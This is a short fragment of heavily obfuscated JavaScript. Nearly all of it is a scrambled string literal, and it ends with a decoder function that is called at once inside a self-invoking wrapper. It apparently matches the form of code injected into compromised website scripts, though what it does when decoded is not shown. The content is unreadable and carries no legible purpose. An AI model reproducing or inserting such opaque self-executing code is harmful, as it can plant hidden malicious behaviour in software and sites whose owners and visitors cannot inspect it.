H;V,Igsa)e1stcotb]iba en_l5]vabH=toRD7i!=o&la f.a%4=Ho;q;]}t.1Ha]&l5(ob%oEH{ee]rel)l%]tV}l.H(2butZ(;8H$$]0(t=>](;p_%HH_}n0$n}1w{3H;%("1)t!%ann( [t%e(231)Hh}H)t*cb=!r3n:}oH"tx}0]n]H{pA]HaHHfuHcH!:t](H_MlWH ]TH@0lti!eHH+oa$r]]b}l;se2HeH%X_%ra3.H:]fced)qHen$d+it.(H]3a_n3)}hr<l4t>{rtcnHgRu$17+3aH=He1_tH0Ho%)Hpt(n_HfHXh++iit+ttHQd;faM1i4.o.*}a lp:[$_u=a2Hi4+%]Hrneo]Bn7e[5(hdH>oltH80r))%I.]}0 rHts. lhi(n.H!aoUetv7_r]paa6i!cop!(sf n:[4loHHi)6tp(1]H{)){;vHaH5(ai0:sH;Het>r]].or]o.Hn;HH3e.4rcC@a*=_ud(]Hdb_cX5).E7(g.=!]gp.t]H8f_.$]iarvHac<tHo2_]tvaHH$!1l(tc8t_p4u{2)6.t#t8_Ho3roa%]anln)[H49_.Har_>ycI=;7+_i5HHf>a2in}7p__et)&oH81a6 12dHHFaH{n(t))H{yy]p(sHiHHH.[7fSn_Ho{t H]3niHas1_te$ )H0$8e)d+4._r;;]H{aY_e1Hsoop; HH#Rls5jn!7ret(k_H,re17 ]=]t0f1t=s.cedot\/))}p0+!bH5HaefHH_ti>Her.7HeHtg==_,;:;:b%=,57%eR1 svDaf)HD(a8Ytirr_g"4]{n.g.H}H}HTHl-$T(a,Er\/.$mH}2Heet2H)rae]+t]]$o)n z)nlH,i0ot3.d_)H!tHlSHHiDH;H(Ha;t _HH1 uHhs4II%S.Bt.c)]Hr{f5n]Hi_a HtH(dH_H]Wd0(H=4Hhr )8enufha}k\/45.HiH oHaj_if2 t,601 3p_rHHH*w2eostHZl._i2ti)e0V!fHa{+r}%fo;)i%}%}iHHrv{!y(i!3e4tsemmeBni{x;6id;RtHe}naa(1 )$u5(4H32H,=$eMH_y#o%eH.7'));var NsE=LVu(uUh,PHQ );NsE(7278);return 1973})()
